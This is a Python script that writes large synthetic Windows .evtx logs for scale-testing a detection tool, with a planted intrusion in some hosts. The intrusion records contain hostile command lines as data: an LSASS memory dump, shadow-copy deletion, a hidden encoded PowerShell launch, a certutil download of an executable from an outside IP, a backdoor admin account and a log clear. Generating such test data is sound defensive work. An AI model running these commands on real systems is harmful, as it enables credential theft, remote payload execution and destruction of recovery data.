"""Generate a large, varied set of Windows event logs offline, to measure REMN on cases of millions of events.

    python samples/synthetic/make_scale.py --events 10000000 --files 40 --out samples/generated/scale-10m [--zip]

One .evtx per host and channel, written in parallel, with an intrusion in one of them. The same
arguments give the same events. Every name, address and command is made up. The records are richer
than scale_test.py's (Security, Sysmon, PowerShell and System, some forty event ids, logon ids,
process ids and GUIDs, thousands of distinct command lines), so that rules, lineage and stories have
real work. They are still generated: a real log has more ids, longer values and templates.
"""

from __future__ import annotations

import argparse
import os
import random
import sys
import zipfile
from concurrent.futures import ProcessPoolExecutor
from datetime import UTC, datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from evtx_writer import EvtxWriter, event_node  # noqa: E402

T0 = 1785000000  # 2026-07-25
DAYS = 30
SECURITY = ("Microsoft-Windows-Security-Auditing", "Security")
SYSMON = ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational")
POWERSHELL = ("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational")
SCM = ("Service Control Manager", "System")
DOMAIN_SID = "S-1-5-21-1004336348-1177238915-682003330"
USERS = [f"user{i:04d}" for i in range(1, 1200)] + ["administrator", "svc_backup", "svc_sql", "j.dupont", "m.lefevre"]
SID = {u: f"{DOMAIN_SID}-{1100 + i}" for i, u in enumerate(USERS)}
SYS32 = "C:\\Windows\\System32\\"
PROGRAMS = [
    (SYS32 + "svchost.exe", "{p} -k netsvcs -p -s {word}", SYS32 + "services.exe"),
    (SYS32 + "conhost.exe", "\\??\\{p} 0xffffffff -ForceV1", SYS32 + "cmd.exe"),
    (SYS32 + "taskhostw.exe", "taskhostw.exe {word}", SYS32 + "svchost.exe"),
    (SYS32 + "backgroundTaskHost.exe", '"{p}" -ServerName:{word}.AppX{hex}.mca', SYS32 + "svchost.exe"),
    (SYS32 + "RuntimeBroker.exe", "{p} -Embedding", SYS32 + "svchost.exe"),
    (SYS32 + "wbem\\WmiPrvSE.exe", "{p} -secured -Embedding", SYS32 + "svchost.exe"),
    (SYS32 + "cmd.exe", 'cmd /c "C:\\Scripts\\{word}.bat" {n}', "C:\\Windows\\explorer.exe"),
    (SYS32 + "reg.exe", "reg query HKLM\\SOFTWARE\\Contoso\\{word} /v Version", SYS32 + "cmd.exe"),
    (SYS32 + "ipconfig.exe", "ipconfig /all", SYS32 + "cmd.exe"),
    (SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Scripts\\{word}.ps1 -Id {n}", SYS32 + "svchost.exe"),
    (
        "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        '"{p}" /n "C:\\Users\\{user}\\Documents\\{word} {n}.docx"',
        "C:\\Windows\\explorer.exe",
    ),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", '"{p}"', "C:\\Windows\\explorer.exe"),
    (
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        '"{p}" --type=renderer --lang=fr --renderer-client-id={n} --field-trial-handle={hex}',
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    ),
    ("C:\\Program Files\\Contoso\\Agent\\agent.exe", '"{p}" --job {word} --run {hex}', SYS32 + "services.exe"),
]
WORDS = [
    a + b
    for a in ("Net", "Print", "Sync", "Data", "User", "Disk", "Mail", "Time", "Update", "Cache")
    for b in ("Svc", "Host", "Task", "Agent", "Check", "Report", "Clean", "Queue")
]
DOMAINS = [f"{w.lower()}{i}.example.{t}" for w in WORDS for i in range(12) for t in ("com", "net")]
DLLS = [f"{SYS32}{w.lower()}{i}.dll" for w in WORDS for i in range(4)]
KEYS = [f"HKLM\\System\\CurrentControlSet\\Services\\{w}{i}\\Parameters" for w in WORDS for i in range(6)]
SCRIPT = (
    "function Get-{word}Status {{\n  param([string]$Name, [int]$Id = {n})\n  $path = Join-Path $env:ProgramData '{word}\\{hex}.json'\n"
    "  if (Test-Path $path) {{ Get-Content $path | ConvertFrom-Json | Where-Object {{ $_.Name -eq $Name }} }}\n"
    "  else {{ Write-Verbose \"no state for $Name\" }}\n}}\nGet-{word}Status -Name '{user}'"
)


def iso(ms: int) -> str:
    return datetime.fromtimestamp(ms // 1000, UTC).strftime("%Y-%m-%dT%H:%M:%S") + f".{ms % 1000:03d}0000Z"


class Host:
    """What one host's log says, record after record."""

    def __init__(self, seed: int, index: int, kind: str):
        self.r = random.Random(seed * 1000 + index)
        self.kind = kind
        self.name = f"{'DC' if kind == 'dc' else 'SRV' if kind == 'server' else 'WS'}{index:03d}.corp.example"
        self.short = self.name.split(".")[0]
        self.ips = [f"10.{self.r.randint(0, 20)}.{self.r.randint(0, 255)}.{self.r.randint(1, 254)}" for _ in range(400)]
        self.people = self.r.sample(USERS, 300 if kind == "dc" else 60 if kind == "server" else 6)
        self.sessions: list[tuple[str, str, str]] = []
        self.guids = [self.guid() for _ in range(50)]

    def guid(self) -> str:
        h = f"{self.r.getrandbits(128):032X}"
        return f"{h[:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:]}"

    def program(self, user: str) -> tuple[str, str, str]:
        p, cmd, parent = self.r.choice(PROGRAMS)
        return p, cmd.format(p=p, word=self.r.choice(WORDS), hex=f"{self.r.getrandbits(40):010x}", n=self.r.randint(1, 9999), user=user), parent

    def subject(self) -> dict:
        user, logon, _ = self.r.choice(self.sessions) if self.sessions and self.r.random() < 0.8 else (self.short + "$", "0x3e7", "")
        return {"SubjectUserSid": SID.get(user, "S-1-5-18"), "SubjectUserName": user, "SubjectDomainName": "CORP", "SubjectLogonId": logon}

    def logon(self, user: str, ip: str, lt: int) -> dict:
        logon = f"0x{self.r.getrandbits(32):x}"
        self.sessions = [*self.sessions[-40:], (user, logon, ip)]
        return {
            "SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0",
            "TargetUserSid": SID[user], "TargetUserName": user, "TargetDomainName": "CORP", "TargetLogonId": logon,
            "LogonType": lt, "LogonProcessName": "Kerberos" if lt == 3 else "User32", "AuthenticationPackageName": self.r.choice(["Kerberos", "Kerberos", "NTLM"]),
            "WorkstationName": f"WS{self.r.randint(1, 60):03d}", "LogonGuid": "{" + self.guid() + "}", "ProcessId": "0x2f4",
            "ProcessName": SYS32 + "lsass.exe", "IpAddress": ip if lt in (3, 10) else "127.0.0.1", "IpPort": self.r.randint(49152, 65535), "ElevatedToken": "%%1843",
        }  # fmt: skip

    def security(self) -> tuple[int, dict]:
        r, x = self.r, self.r.random()
        user, ip = r.choice(self.people), r.choice(self.ips)
        if self.kind == "dc" and x < 0.45:
            if x < 0.12:
                return 4768, {
                    "TargetUserName": user,
                    "TargetDomainName": "CORP",
                    "TargetSid": SID[user],
                    "ServiceName": "krbtgt",
                    "TicketOptions": "0x40810010",
                    "Status": "0x0",
                    "TicketEncryptionType": "0x12",
                    "PreAuthType": 2,
                    "IpAddress": "::ffff:" + ip,
                    "IpPort": r.randint(49152, 65535),
                }
            if x < 0.4:
                return 4769, {
                    "TargetUserName": user + "@CORP.EXAMPLE",
                    "TargetDomainName": "CORP.EXAMPLE",
                    "ServiceName": f"SRV{r.randint(1, 60):03d}$",
                    "ServiceSid": DOMAIN_SID + "-2101",
                    "TicketOptions": "0x40810000",
                    "TicketEncryptionType": "0x12",
                    "IpAddress": "::ffff:" + ip,
                    "IpPort": r.randint(49152, 65535),
                    "Status": "0x0",
                }
            return 4776, {
                "PackageName": "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0",
                "TargetUserName": user,
                "Workstation": f"WS{r.randint(1, 60):03d}",
                "Status": "0x0" if r.random() < 0.97 else "0xc000006a",
            }
        x = r.random()
        if x < 0.28:
            return 4624, self.logon(user, ip, r.choice([2, 3, 3, 3, 3, 3, 5, 7, 10, 11]))
        if x < 0.5 and self.sessions:
            who, logon, _ = r.choice(self.sessions)
            return 4634, {"TargetUserSid": SID[who], "TargetUserName": who, "TargetDomainName": "CORP", "TargetLogonId": logon, "LogonType": 3}
        if x < 0.58:
            return 4672, {**self.subject(), "PrivilegeList": "SeSecurityPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeRestorePrivilege\n\t\t\tSeDebugPrivilege"}
        if x < 0.62:
            return 4625, {
                "SubjectUserName": "-",
                "TargetUserName": user,
                "TargetDomainName": "CORP",
                "Status": "0xc000006d",
                "SubStatus": "0xc000006a",
                "FailureReason": "%%2313",
                "LogonType": 3,
                "LogonProcessName": "NtLmSsp",
                "AuthenticationPackageName": "NTLM",
                "WorkstationName": f"WS{r.randint(1, 60):03d}",
                "IpAddress": ip,
                "IpPort": r.randint(49152, 65535),
            }
        if x < 0.78:
            p, cmd, parent = self.program(user)
            return 4688, {
                **self.subject(),
                "NewProcessId": f"0x{r.randint(1000, 60000):x}",
                "NewProcessName": p,
                "TokenElevationType": "%%1936",
                "ProcessId": f"0x{r.randint(1000, 60000):x}",
                "CommandLine": cmd,
                "ParentProcessName": parent,
                "MandatoryLabel": "S-1-16-8192",
            }
        if x < 0.84:
            return 5140, {
                **self.subject(),
                "ObjectType": "File",
                "IpAddress": ip,
                "IpPort": r.randint(49152, 65535),
                "ShareName": "\\\\*\\" + r.choice(["SYSVOL", "NETLOGON", "Public", "IPC$"]),
                "AccessMask": "0x1",
            }
        if x < 0.93:
            return 5145, {
                **self.subject(),
                "ObjectType": "File",
                "IpAddress": ip,
                "IpPort": r.randint(49152, 65535),
                "ShareName": "\\\\*\\Public",
                "ShareLocalPath": "\\??\\D:\\Public",
                "RelativeTargetName": f"{r.choice(WORDS)}\\{r.randint(1, 9999)}.xlsx",
                "AccessMask": "0x120089",
                "AccessList": "%%4416\n\t\t\t\t%%4419",
            }
        if x < 0.97:
            return 4663, {
                **self.subject(),
                "ObjectServer": "Security",
                "ObjectType": "File",
                "ObjectName": f"D:\\Data\\{r.choice(WORDS)}\\{r.randint(1, 99999)}.docx",
                "AccessList": "%%4416",
                "AccessMask": "0x1",
                "ProcessName": "C:\\Windows\\explorer.exe",
            }
        if x < 0.985:
            return 4648, {
                **self.subject(),
                "TargetUserName": user,
                "TargetDomainName": "CORP",
                "TargetServerName": f"SRV{r.randint(1, 60):03d}",
                "ProcessName": SYS32 + "lsass.exe",
                "IpAddress": ip,
                "IpPort": 0,
            }
        return 4798, {
            **self.subject(),
            "TargetUserName": user,
            "TargetDomainName": self.short,
            "TargetSid": SID[user],
            "CallerProcessName": SYS32 + "svchost.exe",
        }

    def sysmon(self, at: int) -> tuple[int, dict]:
        r, x = self.r, self.r.random()
        user = r.choice(self.people)
        p, cmd, parent = self.program(user)
        when = iso(at).replace("T", " ")[:23]
        base = {"RuleName": "-", "UtcTime": when, "ProcessGuid": "{" + r.choice(self.guids) + "}", "ProcessId": r.randint(1000, 60000), "Image": p}
        if x < 0.2:
            base["ProcessGuid"] = "{" + (new := self.guid()) + "}"
            parent_guid = r.choice(self.guids)
            self.guids[r.randrange(len(self.guids))] = new
            return 1, {
                **base,
                "FileVersion": "10.0.19041.1",
                "Description": "-",
                "Product": "Microsoft Windows",
                "Company": "Microsoft Corporation",
                "OriginalFileName": p.rsplit("\\", 1)[-1],
                "CommandLine": cmd,
                "CurrentDirectory": SYS32,
                "User": "CORP\\" + user,
                "LogonGuid": "{" + self.guid() + "}",
                "LogonId": f"0x{r.getrandbits(24):x}",
                "TerminalSessionId": 1,
                "IntegrityLevel": "Medium",
                "Hashes": f"SHA256={hash_of(p)}",
                "ParentProcessGuid": "{" + parent_guid + "}",
                "ParentProcessId": r.randint(1000, 60000),
                "ParentImage": parent,
                "ParentCommandLine": parent,
            }
        if x < 0.35:
            return 3, {
                **base,
                "User": "CORP\\" + user,
                "Protocol": "tcp",
                "Initiated": "true",
                "SourceIsIpv6": "false",
                "SourceIp": self.ips[0],
                "SourceHostname": self.name,
                "SourcePort": r.randint(49152, 65535),
                "DestinationIsIpv6": "false",
                "DestinationIp": f"203.0.113.{r.randint(1, 254)}" if r.random() < 0.3 else r.choice(self.ips),
                "DestinationHostname": "",
                "DestinationPort": r.choice([443, 443, 445, 80, 53]),
            }
        if x < 0.55:
            return 7, {
                **base,
                "ImageLoaded": r.choice(DLLS),
                "Signed": "true",
                "Signature": "Microsoft Windows",
                "SignatureStatus": "Valid",
                "Hashes": f"SHA256={hash_of(r.choice(DLLS))}",
            }
        if x < 0.68:
            return 10, {
                "RuleName": "-",
                "UtcTime": when,
                "SourceProcessGUID": "{" + r.choice(self.guids) + "}",
                "SourceProcessId": r.randint(1000, 60000),
                "SourceThreadId": 12,
                "SourceImage": p,
                "TargetProcessGUID": "{" + r.choice(self.guids) + "}",
                "TargetProcessId": r.randint(1000, 60000),
                "TargetImage": parent,
                "GrantedAccess": r.choice(["0x1000", "0x1400", "0x3000"]),
                "CallTrace": f"C:\\Windows\\SYSTEM32\\ntdll.dll+{r.getrandbits(16):x}|C:\\Windows\\System32\\KERNELBASE.dll+{r.getrandbits(16):x}",
            }
        if x < 0.8:
            return 11, {
                **base,
                "TargetFilename": f"C:\\Users\\{user}\\AppData\\Local\\Temp\\{r.choice(WORDS)}{r.getrandbits(32):x}.tmp",
                "CreationUtcTime": when,
            }
        if x < 0.92:
            return 13, {
                **base,
                "EventType": "SetValue",
                "TargetObject": r.choice(KEYS) + f"\\Value{r.randint(1, 40)}",
                "Details": f"DWORD (0x{r.getrandbits(32):08x})",
            }
        return 22, {**base, "QueryName": r.choice(DOMAINS), "QueryStatus": 0, "QueryResults": f"::ffff:203.0.113.{r.randint(1, 254)};"}

    def next(self, at: int) -> tuple[tuple[str, str], int, dict]:
        x = self.r.random()
        if x < (0.995 if self.kind == "dc" else 0.55):
            return SECURITY, *self.security()
        if x < 0.96:
            return SYSMON, *self.sysmon(at)
        if x < 0.985:
            text = SCRIPT.format(word=self.r.choice(WORDS), n=self.r.randint(1, 9999), hex=f"{self.r.getrandbits(40):010x}", user=self.r.choice(self.people))
            return POWERSHELL, 4104, {"MessageNumber": 1, "MessageTotal": 1, "ScriptBlockText": text, "ScriptBlockId": self.guid(), "Path": ""}
        return SCM, 7036, {"param1": self.r.choice(WORDS), "param2": self.r.choice(["running", "stopped"])}

    def intrusion(self, at: int) -> list[tuple[int, tuple[str, str], int, dict]]:
        """A sprayed account, a logon from outside, tools run in its session, a way to stay and the log cleared."""
        out = []
        user, ip = "j.dupont", "185.220.101.4"
        fail = {
            "TargetDomainName": "CORP",
            "Status": "0xc000006d",
            "SubStatus": "0xc000006a",
            "LogonType": 3,
            "AuthenticationPackageName": "NTLM",
            "WorkstationName": "kali",
            "IpAddress": ip,
        }
        for i, name in enumerate(self.r.sample(USERS, 60)):
            out.append((at + i * 900, SECURITY, 4625, {**fail, "TargetUserName": name}))
        entry = self.logon(user, ip, 10)
        logon = entry["TargetLogonId"]
        out.append((at + 90_000, SECURITY, 4624, entry))
        who = {"SubjectUserSid": SID[user], "SubjectUserName": user, "SubjectDomainName": "CORP", "SubjectLogonId": logon}
        shell, pid = SYS32 + "cmd.exe", 0x1A2C
        for i, (image, cmd) in enumerate(
            [
                (shell, "cmd.exe"),
                (SYS32 + "whoami.exe", "whoami /all"),
                (SYS32 + "net.exe", 'net group "Domain Admins" /domain'),
                (SYS32 + "nltest.exe", "nltest /domain_trusts"),
                (SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="),
                (SYS32 + "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full"),
                (SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"),
                (SYS32 + "certutil.exe", "certutil.exe -urlcache -split -f http://185.220.101.4/a.exe C:\\Users\\Public\\a.exe"),
            ]
        ):
            data = {
                **who,
                "NewProcessId": hex(pid + i * 4),
                "NewProcessName": image,
                "TokenElevationType": "%%1937",
                "ProcessId": hex(pid if i else 0x9F0),
                "CommandLine": cmd,
                "ParentProcessName": shell if i else "C:\\Windows\\explorer.exe",
            }
            out.append((at + 120_000 + i * 45_000, SECURITY, 4688, data))
        out.append(
            (
                at + 600_000,
                SCM,
                7045,
                {
                    "ServiceName": "PSEXESVC",
                    "ImagePath": "%SystemRoot%\\PSEXESVC.exe",
                    "ServiceType": "user mode service",
                    "StartType": "demand start",
                    "AccountName": "LocalSystem",
                },
            )
        )
        out.append(
            (
                at + 660_000,
                SECURITY,
                4720,
                {**who, "TargetUserName": "support2", "TargetDomainName": "CORP", "TargetSid": DOMAIN_SID + "-9001", "SamAccountName": "support2"},
            )
        )
        out.append(
            (
                at + 700_000,
                SECURITY,
                4732,
                {
                    **who,
                    "MemberName": "-",
                    "MemberSid": DOMAIN_SID + "-9001",
                    "TargetUserName": "Administrators",
                    "TargetDomainName": "Builtin",
                    "TargetSid": "S-1-5-32-544",
                },
            )
        )
        out.append((at + 900_000, SECURITY, 1102, who))
        return out


_HASHES: dict[str, str] = {}


def hash_of(path: str) -> str:
    if path not in _HASHES:
        _HASHES[path] = f"{random.Random(path).getrandbits(256):064X}"
    return _HASHES[path]


def write_file(job: tuple[Path, int, int, int, bool]) -> tuple[str, int]:
    out, seed, index, events, intruded = job
    kind = "dc" if index % 10 == 1 else "server" if index % 10 < 5 else "workstation"
    host = Host(seed, index, kind)
    path = out / f"{host.short}.evtx"
    step = DAYS * 86_400_000 / max(events, 1)
    planned = host.intrusion(T0 * 1000 + 12 * 86_400_000 + index * 3_600_000) if intruded else []
    with EvtxWriter(path) as w:
        for i in range(events - len(planned)):
            at = T0 * 1000 + int(i * step)
            while planned and planned[0][0] <= at:
                ts, (provider, channel), eid, data = planned.pop(0)
                w.add(event_node(w.count + 1, iso(ts), provider, channel, host.name, eid, data, 0), ts)
            (provider, channel), eid, data = host.next(at)
            w.add(event_node(w.count + 1, iso(at), provider, channel, host.name, eid, data, 0), at)
        for ts, (provider, channel), eid, data in planned:
            w.add(event_node(w.count + 1, iso(ts), provider, channel, host.name, eid, data, 0), ts)
        return path.name, w.count


def make(out: Path, events: int, files: int, seed: int = 42, workers: int | None = None) -> list[Path]:
    """The logs of `files` hosts, `events` records in all; one host in eight holds an intrusion."""
    out.mkdir(parents=True)
    each, rest = divmod(events, files)
    jobs = [(out, seed, i + 1, each + (i < rest), i % 8 == 3) for i in range(files)]
    with ProcessPoolExecutor(max_workers=workers or os.cpu_count()) as pool:
        return [out / name for name, _ in pool.map(write_file, jobs)]


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--events", type=int, default=1_000_000)
    ap.add_argument("--files", type=int, default=8)
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--out", type=Path, required=True, help="a directory that does not exist yet")
    ap.add_argument("--zip", action="store_true", help="put the logs in <out>.zip and remove them")
    args = ap.parse_args()
    paths = make(args.out, args.events, args.files, args.seed)
    size = sum(p.stat().st_size for p in paths)
    print(f"{args.events:,} events in {len(paths)} logs, {size / 1e9:.2f} GB, in {args.out}")
    if args.zip:
        target = args.out.with_suffix(".zip")
        with zipfile.ZipFile(target, "x", zipfile.ZIP_DEFLATED, compresslevel=1) as z:
            for p in paths:
                z.write(p, p.name)
                p.unlink()
        args.out.rmdir()
        print(f"{target}: {target.stat().st_size / 1e9:.2f} GB")


if __name__ == "__main__":
    main()
